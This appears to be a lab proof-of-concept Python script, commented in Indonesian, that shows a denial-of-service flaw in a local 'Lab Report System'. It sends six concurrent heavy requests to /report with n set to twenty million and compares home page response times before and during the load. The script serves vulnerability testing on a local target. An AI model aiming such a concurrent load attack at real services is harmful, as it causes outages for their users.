"""
Load test sederhana untuk membuktikan DoS pada target Lab Report System.
Jalankan: pip install requests
          python load_test.py

Script ini:
1. Mengukur baseline response time halaman home (sebelum serangan)
2. Mengirim beberapa request berat ke /report secara BERSAMAAN (concurrent)
3. Mengukur response time halaman home LAGI, di tengah-tengah serangan berlangsung
4. Membandingkan hasilnya sebagai bukti DoS
"""

import time
import requests
import concurrent.futures

BASE_URL = "http://127.0.0.1:5000"


def ukur_home():
    """Ukur waktu respons halaman home."""
    start = time.time()
    try:
        r = requests.get(f"{BASE_URL}/", timeout=30)
        elapsed = time.time() - start
        return elapsed, r.status_code
    except requests.exceptions.Timeout:
        return 30.0, "TIMEOUT"


def serangan(n):
    """Kirim satu request berat ke /report."""
    start = time.time()
    try:
        requests.get(f"{BASE_URL}/report", params={"n": n}, timeout=60)
    except Exception as e:
        print(f"  [attack thread] error/timeout: {e}")
    return time.time() - start


def main():
    N_ATTACK = 20_000_000     # besar angka serangan
    JUMLAH_ATTACKER = 6       # jumlah request serangan bersamaan (simulasi banyak user)

    print("=" * 50)
    print("1. BASELINE — response time home page (normal)")
    print("=" * 50)
    for i in range(3):
        elapsed, status = ukur_home()
        print(f"  Request {i+1}: {elapsed:.3f} detik (status {status})")

    print()
    print("=" * 50)
    print(f"2. MELANCARKAN SERANGAN — {JUMLAH_ATTACKER} request bersamaan ke /report?n={N_ATTACK}")
    print("=" * 50)

    with concurrent.futures.ThreadPoolExecutor(max_workers=JUMLAH_ATTACKER + 1) as executor:
        # Lempar semua request serangan secara bersamaan
        attack_futures = [
            executor.submit(serangan, N_ATTACK) for _ in range(JUMLAH_ATTACKER)
        ]

        # Beri jeda sangat singkat
        time.sleep(0.5)

        print("\n3. MENGUKUR response time home page DI TENGAH SERANGAN:")
        for i in range(3):
            elapsed, status = ukur_home()
            print(f"  Request korban {i+1}: {elapsed:.3f} detik (status {status})")

        # Tunggu semua serangan selesai
        hasil_attack = [f.result() for f in attack_futures]

    print()
    print("=" * 50)
    print("RINGKASAN")
    print("=" * 50)
    print(f"Waktu masing-masing request serangan: {[round(t, 2) for t in hasil_attack]} detik")
    print("Bandingkan waktu 'baseline' vs 'korban di tengah serangan' di atas.")
    print("Jika waktu korban jauh lebih lambat (atau TIMEOUT), itu bukti DoS berhasil.")


if __name__ == "__main__":
    main()